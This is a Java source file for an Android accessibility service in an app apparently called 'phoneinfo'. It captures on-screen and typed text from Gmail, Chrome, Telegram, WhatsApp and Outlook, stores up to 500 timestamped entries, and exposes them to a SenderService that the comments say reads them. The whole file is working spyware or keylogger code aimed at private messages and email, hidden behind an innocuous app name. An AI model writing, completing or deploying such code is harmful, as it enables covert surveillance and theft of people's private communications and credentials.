package com.example.phoneinfo;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.LinkedList;
import java.util.Locale;

public class MyAccessibilityService extends AccessibilityService {

    // ─── Storage for captured events ─────────────────────
    // NOTE: renamed from `private ... captured` -> `public static ... capturedText`
    // so SenderService.java's existing lines 130-133 compile unmodified:
    //   synchronized (MyAccessibilityService.capturedText) {
    //       ... MyAccessibilityService.capturedText.size() ...
    //       ... MyAccessibilityService.capturedText.get(i) ...
    //   }
    public static final LinkedList<String> capturedText = new LinkedList<>();
    private static final int MAX_ENTRIES = 500;

    // ─── Target packages to monitor ──────────────────────
    private static final String[] TARGET_PACKAGES = {
            "com.google.android.gm",       // Gmail
            "com.android.chrome",          // Chrome
            "org.telegram.messenger",      // Telegram
            "com.whatsapp",                // WhatsApp
            "com.microsoft.outlook",       // Outlook
            "com.microsoft.office.outlook" // Outlook (alternate package)
    };

    // ═══════════════════════════════════════════════════
    //  LIFECYCLE
    // ═══════════════════════════════════════════════════

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
                | AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED
                | AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.notificationTimeout = 100;
        setServiceInfo(info);
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;

        String pkg = event.getPackageName() != null
                ? event.getPackageName().toString() : "";

        // Only capture from target apps
        boolean isTarget = false;
        for (String t : TARGET_PACKAGES) {
            if (pkg.equals(t)) {
                isTarget = true;
                break;
            }
        }
        if (!isTarget) return;

        StringBuilder sb = new StringBuilder();
        sb.append("[").append(new SimpleDateFormat(
                "HH:mm:ss", Locale.US).format(new Date())).append("] ");
        sb.append(pkg).append(" | Event: ").append(eventTypeName(event));

        CharSequence title = event.getContentDescription();
        if (title != null && title.length() > 0) {
            sb.append(" | Content: ").append(title.toString());
        }

        // Extract visible text from node tree
        AccessibilityNodeInfo root = event.getSource();
        if (root != null) {
            extractText(root, sb, 0);
            root.recycle();
        }

        String entry = sb.toString();

        // Store with cap
        synchronized (capturedText) {
            capturedText.addLast(entry);
            while (capturedText.size() > MAX_ENTRIES) {
                capturedText.removeFirst();
            }
        }
    }

    @Override
    public void onInterrupt() {
        // no-op
    }

    // ═══════════════════════════════════════════════════
    //  STATIC ACCESSOR — used by MainActivity & SenderService
    // ═══════════════════════════════════════════════════

    /**
     * Returns the most recently captured text entries,
     * up to {@code limit} lines. Thread-safe.
     */
    public static String getLastCaptures(int limit) {
        synchronized (capturedText) {
            if (capturedText.isEmpty()) return null;
            int start = Math.max(0, capturedText.size() - limit);
            StringBuilder sb = new StringBuilder();
            for (int i = start; i < capturedText.size(); i++) {
                sb.append(capturedText.get(i)).append("\n");
            }
            return sb.toString();
        }
    }

    // ═══════════════════════════════════════════════════
    //  PRIVATE HELPERS
    // ═══════════════════════════════════════════════════

    private String eventTypeName(AccessibilityEvent event) {
        switch (event.getEventType()) {
            case AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED:
                return "WINDOW_STATE";
            case AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED:
                return "CONTENT_CHANGED";
            case AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED:
                return "TEXT_CHANGED";
            default:
                return "OTHER(" + event.getEventType() + ")";
        }
    }

    private void extractText(AccessibilityNodeInfo node,
                              StringBuilder sb, int depth) {
        if (node == null || depth > 8) return;

        CharSequence text = node.getText();
        if (text != null && text.length() > 0 && text.length() < 200) {
            sb.append("\n  > ").append(text.toString().trim());
        }

        int count = node.getChildCount();
        for (int i = 0; i < Math.min(count, 30); i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null) {
                extractText(child, sb, depth + 1);
                child.recycle();
            }
        }
    }
}
